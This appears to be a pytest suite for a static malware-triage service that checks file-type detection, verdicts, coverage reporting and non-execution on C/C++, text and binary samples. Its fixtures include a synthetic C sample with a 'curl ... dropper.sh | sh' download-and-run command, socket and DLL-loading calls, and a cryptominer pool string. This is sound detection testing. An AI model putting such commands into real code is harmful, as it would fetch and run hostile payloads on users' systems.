"""K4: bounded static triage, C/C++ source path and status/judgment separation."""
import ast
import hashlib
from pathlib import Path

import pytest
from sqlalchemy import delete, select

from app.core.config import settings
from app.models.models import AnalysisJob
from app.services import static_triage
from app.services.file_analysis import analyze_sample, run_analysis_job

CALCULATOR_CPP = r"""
#include <iostream>
#include <string>

class Calculator {
public:
    double add(double a, double b) { return a + b; }
    double sub(double a, double b) { return a - b; }
    double mul(double a, double b) { return a * b; }
    double div(double a, double b) {
        if (b == 0) {
            std::cerr << "division by zero" << std::endl;
            return 0;
        }
        return a / b;
    }
};

int main() {
    Calculator calc;
    double left = 0, right = 0;
    char op = '+';
    std::cout << "Calculator: ";
    std::cin >> left >> op >> right;
    switch (op) {
        case '+': std::cout << calc.add(left, right); break;
        case '-': std::cout << calc.sub(left, right); break;
        case '*': std::cout << calc.mul(left, right); break;
        case '/': std::cout << calc.div(left, right); break;
        default: std::cout << "unknown operator";
    }
    return 0;
}
"""


def test_benign_cpp_calculator_is_complete_with_explicit_coverage(tmp_path):
    path = tmp_path / "calculator.cpp"
    path.write_bytes(CALCULATOR_CPP.encode("utf-8"))

    report = analyze_sample(str(path), "calculator.cpp")
    triage = report["static_triage"]

    assert triage["file_type"] == "source_cpp"
    assert triage["status"] == "complete"
    assert report["analysis_status"] == "complete"
    assert report["file_type"] == "source_cpp"
    assert triage["verdict"] == "no_indicators_in_declared_checks"
    assert triage["verdict"] not in ("clean", "unknown")
    assert report["verdict"] == triage["verdict"]
    assert "not a benign verdict" in triage["verdict_reason"]
    assert triage["confidence"] == "medium"
    assert triage["confidence_reason"]
    assert triage["findings"] == []
    assert triage["network_literals"] == {"urls": [], "domains": [], "ips": []}
    # C++ member access (calc.add) must not be reported as an IOC domain.
    assert "calc.add" not in report["iocs"]["domains"]
    assert report["iocs"]["domains"] == []
    assert "do not treat as benign" in triage["next_step"]
    assert "no further action required" not in triage["next_step"]

    checks = {c["name"]: c["status"] for c in triage["coverage"]["checks"]}
    assert checks["format_detection"] == "ran"
    assert checks["c_structure_scan"] == "ran"
    assert checks["risky_api_scan"] == "ran"
    assert checks["string_literal_scan"] == "ran"
    assert checks["preprocessor_expansion"] == "skipped"
    assert checks["compilation"] == "skipped"
    assert checks["execution"] == "skipped"
    assert triage["coverage"]["formats"] == ["source_cpp"]
    assert triage["coverage"]["limits"]["max_source_bytes"] == static_triage.SOURCE_MAX_BYTES

    functions = {entry["name"]: entry["line"] for entry in triage["structure"]["functions"]}
    assert {"add", "sub", "mul", "div", "main"} <= set(functions)
    assert functions["main"] > 15
    assert [entry["name"] for entry in triage["structure"]["classes"]] == ["Calculator"]
    classes = triage["structure"]["classes"][0]
    assert classes["line"] == 5
    assert "iostream" in triage["structure"]["includes"]
    assert "string" in triage["structure"]["includes"]
    assert triage["structure"]["line_count"] > 20
    assert triage["structure"]["truncated"] is False
    assert triage["structure"]["malformed"] == []

    assert triage["tool"]["name"] == "kraken-static"
    assert triage["tool"]["version"] == settings.APP_VERSION
    assert triage["unknowns"]
    assert "static-only" in report["provenance"]
    assert report["sha256"] == hashlib.sha256(CALCULATOR_CPP.encode()).hexdigest()


def test_text_without_indicators_warns_not_to_treat_as_benign(tmp_path):
    path = tmp_path / "note.txt"
    path.write_text("hello world", encoding="utf-8")
    triage = analyze_sample(str(path), "note.txt")["static_triage"]
    assert triage["verdict"] == "no_indicators_in_declared_checks"
    assert "not a benign verdict" in triage["verdict_reason"]
    assert "do not treat as benign" in triage["next_step"]


def test_malformed_source_is_partial_and_inconclusive(tmp_path):
    path = tmp_path / "broken.cpp"
    path.write_text("int main() {\n  if (x) {\n    return 1;\n", encoding="utf-8")

    report = analyze_sample(str(path), "broken.cpp")
    triage = report["static_triage"]

    assert triage["status"] == "partial"
    assert report["analysis_status"] == "partial"
    assert triage["verdict"] == "inconclusive"
    assert "unbalanced braces" in triage["verdict_reason"]
    assert triage["confidence"] == "low"
    assert "do not treat as benign" in triage["next_step"]
    assert triage["structure"]["truncated"] is False
    assert any("unbalanced braces" in item for item in triage["structure"]["malformed"])
    checks = {c["name"]: c["status"] for c in triage["coverage"]["checks"]}
    assert checks["syntax_consistency"] == "limit"

    comment = tmp_path / "comment.c"
    comment.write_text("/* never closed\nint main() { return 0; }\n", encoding="utf-8")
    triage = analyze_sample(str(comment), "comment.c")["static_triage"]
    assert triage["status"] == "partial"
    assert any("unterminated block comment" in item for item in triage["structure"]["malformed"])


def test_synthetic_indicators_report_lines_severity_and_provenance(tmp_path):
    source = (
        "#include <cstdlib>\n"
        "#include <sys/socket.h>\n"
        "int main() {\n"
        "    char buf[64];\n"
        "    strcpy(buf, \"AAAA\");\n"
        "    system(\"curl http://198.51.100.23/dropper.sh | sh\");\n"
        "    int s = socket(AF_INET, SOCK_STREAM, 0);\n"
        "    connect(s, 0, 0);\n"
        "    LoadLibraryA(\"evil.dll\");\n"
        "    const char *marker = \"stratum+tcp://pool.example.com:3333 xmrig\";\n"
        "    return 0;\n"
        "}\n"
    )
    path = tmp_path / "synthetic.c"
    path.write_text(source, encoding="utf-8")

    report = analyze_sample(str(path), "synthetic.c")
    triage = report["static_triage"]

    assert triage["file_type"] == "source_c"
    assert triage["status"] == "complete"
    assert triage["verdict"] == "indicators_observed"
    assert report["verdict"] == "indicators_observed"
    assert triage["confidence"] == "medium"

    findings = triage["findings"]
    by_rule = {}
    for item in findings:
        by_rule.setdefault(item["rule"], []).append(item)
    assert set(by_rule) >= {
        "command_exec", "unsafe_string_api", "network_api",
        "dynamic_loading", "suspicious_literal",
    }
    command = by_rule["command_exec"][0]
    assert command["line"] == 6
    assert command["offset"] >= 0
    assert command["severity"] == "high"
    assert command["category"] == "execution"
    assert "system(" in command["evidence"]
    assert command["source"] == "code"
    assert by_rule["unsafe_string_api"][0]["line"] == 5
    assert by_rule["unsafe_string_api"][0]["severity"] == "low"
    assert [item["line"] for item in by_rule["network_api"]] == [7, 8]
    assert by_rule["dynamic_loading"][0]["line"] == 9
    literal = by_rule["suspicious_literal"][0]
    assert literal["line"] == 10
    assert literal["source"] == "string_literal"
    assert literal["severity"] == "high"

    literals = triage["network_literals"]
    assert any("http://198.51.100.23/dropper.sh" in url for url in literals["urls"])
    assert "198.51.100.23" in literals["ips"]
    assert "pool.example.com" in literals["domains"]
    assert all(len(item["evidence"]) <= static_triage.EVIDENCE_MAX_CHARS for item in findings)


def test_oversized_and_long_source_are_partial(tmp_path, monkeypatch):
    monkeypatch.setattr(static_triage, "SOURCE_MAX_BYTES", 512)
    oversized = tmp_path / "big.cpp"
    oversized.write_text("int main() {\n" + "// filler line\n" * 200 + "}\n", encoding="utf-8")
    triage = analyze_sample(str(oversized), "big.cpp")["static_triage"]
    assert triage["status"] == "partial"
    assert triage["structure"]["truncated"] is True
    assert "truncated" in triage["verdict_reason"]
    assert triage["verdict"] in ("inconclusive", "indicators_observed")
    checks = {c["name"]: c["status"] for c in triage["coverage"]["checks"]}
    assert checks["c_structure_scan"] == "limit"

    monkeypatch.setattr(static_triage, "SOURCE_MAX_BYTES", 2 * 1024 * 1024)
    monkeypatch.setattr(static_triage, "SOURCE_MAX_LINES", 50)
    long_source = tmp_path / "long.c"
    long_source.write_text("int x = 1;\n" * 200, encoding="utf-8")
    triage = analyze_sample(str(long_source), "long.c")["static_triage"]
    assert triage["status"] == "partial"
    assert triage["structure"]["truncated"] is True
    assert triage["structure"]["line_count"] == 200
    assert triage["verdict"] == "inconclusive"
    assert "50 lines" in triage["verdict_reason"]


def test_empty_binary_and_pe_never_claim_clean(tmp_path):
    empty = tmp_path / "empty.bin"
    empty.write_bytes(b"")
    report = analyze_sample(str(empty), "empty.bin")
    assert report["file_type"] == "empty"
    assert report["analysis_status"] == "unsupported"
    assert report["verdict"] == "inconclusive"
    assert "empty file" in report["verdict_reason"]
    assert any("static triage unsupported" in item for item in report["limitations"])

    blob = tmp_path / "blob.bin"
    blob.write_bytes(b"\x00\x01\x02\x03\xff\xfe" * 100)
    report = analyze_sample(str(blob), "blob.bin")
    assert report["file_type"] == "binary"
    assert report["analysis_status"] == "partial"
    assert report["verdict"] == "inconclusive"
    assert report["verdict"] not in ("clean", "unknown")
    assert any("static triage partial" in item for item in report["limitations"])
    checks = {c["name"]: c["status"] for c in report["static_triage"]["coverage"]["checks"]}
    assert checks["format_parser"] == "skipped"
    assert checks["execution"] == "skipped"

    pe = tmp_path / "sample.exe"
    pe.write_bytes(b"MZ" + b"\x00" * 64 + b"http://198.51.100.9/x")
    report = analyze_sample(str(pe), "sample.exe")
    assert report["file_type"] == "pe"
    assert report["static_triage"]["status"] == "partial"
    # IOC strings are real observed indicators; no clean claim either way.
    assert report["verdict"] in ("indicators_observed", "inconclusive")


def test_empty_source_extension_is_unsupported_not_partial(tmp_path):
    path = tmp_path / "empty.cpp"
    path.write_bytes(b"")
    report = analyze_sample(str(path), "empty.cpp")
    assert report["file_type"] == "empty"
    assert report["analysis_status"] == "unsupported"
    assert report["verdict"] == "inconclusive"
    assert report["verdict"] not in ("clean", "unknown")


def test_static_capability_summary_matches_declared_coverage():
    summary = static_triage.capability_summary()
    assert summary["complete"] == [
        "text", "source_c", "source_c_header", "source_cpp", "source_cpp_header"
    ]
    assert set(summary["source_extensions"]) == {
        ".c", ".h", ".cpp", ".cc", ".cxx", ".hpp", ".hh"
    }
    assert summary["partial_strings_only"] == ["pe", "elf", "zip", "binary"]
    assert summary["unsupported"] == ["empty"]
    assert "compilation" in summary["skipped"]
    assert "execution" in summary["skipped"]
    assert summary["limits"]["max_source_bytes"] == static_triage.SOURCE_MAX_BYTES
    assert summary["judgments"] == [
        "indicators_observed",
        "no_indicators_in_declared_checks",
        "inconclusive",
    ]


def test_text_file_status_is_complete_and_indicators_are_explicit(tmp_path):
    path = tmp_path / "notes.txt"
    path.write_text("contact c2.example.com or 203.0.113.9\n", encoding="utf-8")
    report = analyze_sample(str(path), "notes.txt")
    assert report["file_type"] == "text"
    assert report["analysis_status"] == "complete"
    assert report["verdict"] == "indicators_observed"
    assert "203.0.113.9" in report["iocs"]["ips"]

    clean = tmp_path / "plain.txt"
    clean.write_text("just a normal note\n", encoding="utf-8")
    report = analyze_sample(str(clean), "plain.txt")
    assert report["analysis_status"] == "complete"
    assert report["verdict"] == "no_indicators_in_declared_checks"
    assert report["verdict"] not in ("clean", "benign")


def test_triage_never_executes_or_compiles_and_has_no_process_imports(tmp_path):
    marker = tmp_path / "pwned.txt"
    source = (
        "#include <cstdlib>\n"
        f'int main() {{ system("echo pwned > {marker.as_posix()}"); return 0; }}\n'
    )
    path = tmp_path / "evil.cpp"
    path.write_text(source, encoding="utf-8")
    report = analyze_sample(str(path), "evil.cpp")
    assert report["verdict"] == "indicators_observed"
    assert not marker.exists()

    tree = ast.parse(Path(static_triage.__file__).read_text(encoding="utf-8"))
    imported = {
        alias.name.split(".")[0]
        for node in ast.walk(tree)
        if isinstance(node, ast.Import)
        for alias in node.names
    }
    imported |= {
        node.module.split(".")[0]
        for node in ast.walk(tree)
        if isinstance(node, ast.ImportFrom) and node.module
    }
    assert imported <= {"__future__", "re", "bisect", "typing"}
    for banned in ("subprocess", "os", "shutil", "ctypes", "tempfile"):
        assert banned not in imported


@pytest.mark.asyncio
async def test_cpp_source_job_report_keeps_status_and_judgment(
    tmp_path, monkeypatch, test_session_factory
):
    monkeypatch.setattr(settings, "FILE_ANALYSIS_STORAGE_DIR", str(tmp_path))
    sample = tmp_path / "calculator.cpp"
    sample.write_bytes(CALCULATOR_CPP.encode("utf-8"))
    job_id = "k4-cpp-calculator"
    async with test_session_factory() as db:
        await db.execute(delete(AnalysisJob).where(AnalysisJob.job_id == job_id))
        db.add(AnalysisJob(
            job_id=job_id, sha256=hashlib.sha256(sample.read_bytes()).hexdigest(),
            filename="calculator.cpp", size=sample.stat().st_size,
            storage_path=str(sample), status="queued",
            report={"requested_engines": ["kraken"]},
        ))
        await db.commit()

    assert await run_analysis_job(job_id, test_session_factory) is True
    async with test_session_factory() as db:
        row = (await db.execute(
            select(AnalysisJob).where(AnalysisJob.job_id == job_id)
        )).scalars().first()
        assert row.status == "completed"
        report = row.report
        assert report["requested_engines"] == ["kraken"]
        assert report["sha256"] == hashlib.sha256(sample.read_bytes()).hexdigest()
        assert report["analysis_status"] == "complete"
        assert report["static_triage"]["status"] == "complete"
        assert report["static_triage"]["verdict"] == "no_indicators_in_declared_checks"
        assert report["verdict"] == "no_indicators_in_declared_checks"
        assert report["static_triage"]["file_type"] == "source_cpp"
        assert report["detonation"]["status"] in ("disabled", "not_requested")
        await db.delete(row)
        await db.commit()


def test_analysis_ui_renders_triage_fields():
    js_path = Path(__file__).resolve().parents[2] / "app" / "static" / "js" / "analysis.js"
    js = js_path.read_text(encoding="utf-8")
    assert "function renderStaticTriage" in js
    assert "function triageStatusBadge" in js
    for needle in ("static_triage", "analysis_status", "verdict_reason", "next_step", "Coverage and checks", "Static findings"):
        assert needle in js
    assert "renderStaticTriage(report)" in js
